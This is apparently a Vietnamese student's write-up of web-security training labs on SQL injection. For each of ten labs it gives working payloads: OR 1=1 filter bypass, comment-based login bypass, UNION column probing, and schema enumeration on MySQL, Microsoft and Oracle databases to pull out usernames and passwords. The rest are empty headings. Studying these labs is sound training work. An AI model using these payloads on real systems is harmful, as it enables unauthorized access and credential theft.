# APPRENTICE
## Bài 1: SQL injection vulnerability in WHERE clause allowing retrieval of hidden data
![alt text](image.png)
- Bài lab chứa một lỗ hổng SQL injection trong chức năng **product category filter**
- Mục tiêu: Thực hiện một cuộc tấn công SQL injection để khiển ứng dụng hiển thị toàn bộ sản phẩm (cả phát hành release = 1 và chưa phát hành release = 0)
- Thực hiện:
Khi ta sử dụng chức năng filter của trang web, nó sẽ nhận tham số để filter trên URL và đẩy tham số vào câu query. Để khai thác, ta sẽ đổi tham số thành `Gift' OR 1=1--`. Câu query sẽ thành

    `SELECT * FROM products WHERE category = 'Gifts' OR 1=1 --'`
- Kết quả:

![alt text](image-1.png)

---

## Bài 2: SQL injection vulnerability allowing login bypass
![alt text](image-2.png)
- Bài lab chứa một lỗ hổng SQL injection trong chức năng **login**
- Mục tiêu: Thực hiện một cuộc tấn công SQL để đăng nhập vào thiết bị với người dùng `administrator`
- Thực hiện:
Ta có thể chỉnh sửa tham số username để bỏ qua điều kiện của password bằng giá trị `administrator'--`

![alt text](image-3.png)
- Kết quả:
  
![alt text](image-4.png)

---

# PRACTITIONER
## Bài 3: SQL injection UNION attack, determining the number of columns returned by the query
![alt text](image-5.png)
- Bài lab chứa một lỗ hổng SQL injection trong chức năng **product category filter**
- Mục tiêu: Xác định số lượng cột được trả về
- Thực hiện:
Để xác định số cột, ta sử dụng toán tử UNION để ghép bảng này với bảng khác (ta sẽ tạo), toán tử này yêu cầu 2 bảng có cùng số cột, nên ta có thể nhờ đó xác định đúng kết quả.
`SELECT * FROM products WHERE category = 'Gifts' UNION SELECT NULL,NULL,NULL --'`

![alt text](image-6.png)

---

## Bài 4: SQL injection UNION attack, finding a column containing text
![alt text](image-7.png)
- Bài lab chứa một lỗ hổng SQL injection trong chức năng **product category filter**
- Mục tiêu: Thực hiện tấn công SQL injection UNION trả về một hàng bổ sung chứa giá trị được cung cấp
- Thực hiện:
  - Đầu tiên, ta phải xác định số cột, có thể sử dụng như bài trước bằng cách sử dụng NULL
  
  `SELECT * FROM products WHERE category = 'Gifts' UNION SELECT NULL,NULL,NULL --'`

  - Tiếp theo, ta lần lượt gửi các payload trong đó chỉ có một cột là dạng chuỗi, còn lại là NULL
```
UNION SELECT 'a',NULL, NULL--
UNION SELECT NULL,'a', NULL--
UNION SELECT NULL, NULL, 'a'--
```
  - Kết quả:
  ![alt text](image-8.png)

---

## Bài 5: SQL injection UNION attack, retrieving data from other tables
![alt text](image-14.png)
- Bài lab chứa một lỗ hổng SQL injection trong chức năng **product category filter**
- Mục tiêu: Thực hiện SQL injection để:
  + Truy xuất tất cả username và password từ bảng user
  + Dùng thông tin thu được để đăng nhập với tài khoản administator
- Thực hiện:
  + Đầu tiên ta xác định số cột, và kết quả có 2 cột.
  + Tiếp theo, thay `SELECT NULL, NULL` thành `SELECT username, password FROM users`
  ![alt text](image-15.png)
- Kết quả:
![alt text](image-16.png)

---

## Bài 6: SQL injection UNION attack, retrieving multiple values in a single column
![alt text](image-9.png)
- Bài lab chứa một lỗ hổng SQL injection trong chức năng **product category filer**
- Mục tiêu: Thực hiện tấn công SQL injection để:
  + Truy xuất tất cả username và password từ bảng user
  + Sử dụng thông tin thu được để đăng nhập với tài khoản administrator
- Thực hiện:
  + Đầu tiên, ta xác định số cột, và biết được bảng hiện tại có 2 cột. 
  + Tuy nhiên khi thay mệnh đề 2 của union thành câu truy vấn lấy username và password như bài trên thì ta gặp lỗi. Nguyên do có thể đến từ việc khác kiểu dữ liệu. 
  + Ta cần xác định xem trong 2 cột của bảng hiện tại có cột nào kiểu string không.
    ```
    UNION SELECT 'a', NULL
    UNION SELECT NULL, 'a'
    ```
    -> Biết được cột thứ 2 có kiểu string
    ![alt text](image-10.png)
  + Lấy account của admin ở cột thứ 2:
    ```
    UNION SELECT NULL, username FROM users--
    ```
    ![alt text](image-11.png)
  + Tương tự lấy password của admin:
    ```
    UNION SELECT NULL, password FROM users--
    ```
    ![alt text](image-12.png)
  + Login tài khoản admin với account và password vừa tìm được
- Kết quả:
![alt text](image-13.png)

---

## Bài 7: SQL injection attack, querying the database type and version on Oracle
![alt text](image-17.png)
- Bài lab chứa một lỗ hổng SQL injection trong chức năng **product category filter** và cơ sở dữ liệu Oracle
- Mục tiêu: Hiển thị version của hệ quản trị cơ sở dữ liệu
- Thực hiện:
  + Xác định số lượng cột được trả về từ truy vấn và cột nào chứa dữ liệu văn bản
  ```
  'UNION SELECT 'abc','def' FROM dual--
  ```
  ![alt text](image-18.png)
  + Sử dụng lệnh sau để lấy version của cơ sở dữ liệu
  ```
  'UNION SELECT BANNER, NULL FROM v$version--
  ```
- Kết quả:

![alt text](image-19.png)

---
## Bài 8: SQL injection attack, querying the database type and version on MySQL and Microsoft
![alt text](image-21.png)
(Tương tự bài 7 chỉ thay câu lệnh dựa trên CSDL khác)
- Bài lab chứa một lỗ hổng SQL injection trong chức năng **product category filter** và cơ sở dữ liệu MySQL và Microsoft
- Mục tiêu: Hiển thị version của hệ quản trị cơ sở dữ liệu
- Thực hiện:
  + Xác định số lượng cột được trả về từ truy vấn và cột nào chứa dữ liệu văn bản
  ```
  'UNION SELECT 'abc','def'--+
  ```
  + Sử dụng lệnh sau để lấy version của cơ sở dữ liệu
  ```
  'UNION SELECT @@version, NULL--+
  ```
- Kết quả:

---

## Bài 9: SQL injection attack, listing the database contents on non-Oracle databases
![alt text](image-20.png)
- Bài lab chứa một lỗ hổng SQL injection trong chức năng **product category filter** và cơ sở dữ liệu MySQL và Microsoft
  + Xác định tên bảng chứa thông tin tài khoản
  + Xác định các cột mà bảng đó chứa
  + Truy xuất nội dung bảng để lấy username/password của tất cả người dùng
- Mục tiêu: Sử dụng SQL injection để lấy thông tin đăng nhập và đăng nhập với tài khoản `administrator`
- Thực hiện:
  + Đầu tiên, xác định số lượng cột được trả về từ truy vấn và cột nào chứa dữ liệu văn bản
  ```
  'UNION SELECT 'abc','def'--
  ```
  + Sử dụng bảng hệ thống information_schema.tables để lấy danh sách các bảng 
  ```
  'UNION SELECT table_name,NULL FROM information_schema.tables--
  ```
  + Tìm tên bảng chứa thông tin người dùng bằng cách Ctrl+F sau đó tìm user
  
  ![alt text](image-22.png)
  -> Ta tìm được tên bảng `users_wvpogq`
  + Sau khi xác định được tên bảng, sử dụng payload sau
  ```
  'UNION SELECT column_name, NULL FROM information_schema.  columns WHERE  table_name='users_wvpogq'--
  ```
  để xác định tên cột. Sau đó tìm cột chứa `username` và `password`
  ![alt text](image-23.png)
  -> username = username_fjqiag
  -> password = password_viezaf
  + Sau khi đã biết users_table, username và password, sử dụng payload sau để hiển thị danh sách username và password tương ứng
  ```
  'UNION SELECT username_fjqiag, password_viezaf FROM users_wvpogq--
  ```
  ![alt text](image-24.png)
  -> administrator
     fqy9fqtnj2flxgtcodjn
  - Kết quả: Login thành công với user administrator

---

## Bài 10: SQL injection attack, listing the database contents on Oracle
![alt text](image-25.png)
- Bài lab chứa một lỗ hổng SQL injection trong chức năng **product category filter**
- Mục tiêu: Thực hiện SQL injection để:
  + Lấy thông tin đăng nhập từ database
  + Đăng nhập thành công với tài khoản
- Thực hiện:
  + Đầu tiên, xác định số lượng cột được trả về từ truy vấn và cột nào chứa dữ liệu văn bản (dựa trên bài 7 đối với hệ cơ sở dữ liệu Oracle)
  ```
  'UNION SELECT 'abc','def' FROM dual--
  ```
  + Liệt kê danh sách bảng của cơ sở dữ liệu bằng payload sau:
  ```
  'UNION SELECT table_name,NULL FROM all_tables--
  ```
  ![alt text](image-26.png)
  + Tìm tên bảng có chứa thông tin người dùng
  -> USERS_MLYVIJ
  + Tiếp theo, xác định tên cột
  ```
  'UNION SELECT column_name,NULL FROM all_tab_columns + WHERE + table_name = 'USERS_MLYVIJ'--
  ```
  ![alt text](image-27.png)
  + Tìm tên của các cột chứa username và password
  -> `PASSWORD_YFLWKJ`
     `USERNAME_GKJZGN`
  + Sau khi đã biết table_name, username và password, sử dụng payload sau để hiển thị danh sách username và password tương ứng
  ```
  'UNION SELECT USERNAME_GKJZGN, PASSWORD_YFLWKJ FROM USERS_MLYVIJ--
  ```
  ![alt text](image-28.png)
  -> administrator r5cmozydwffzcanwxhdc
  - Kết quả: Login thành công với user administrator

---

## Bài 11: Blind SQL injection with conditional responses

## Bài 12: Blind SQL injection with conditional errors

## Bài 13: Blind SQL injection with time delays

## Bài 14: Blind SQL injection with time delays and information retrieval

## Bài 15: Blind SQL injection with out-of-band interaction

## Bài 16: Blind SQL injection with out-of-band data exfiltration

## Bài 17: SQL injection with filter bypass via XML encoding

## Bài 18: Visible error-based SQL injection



  
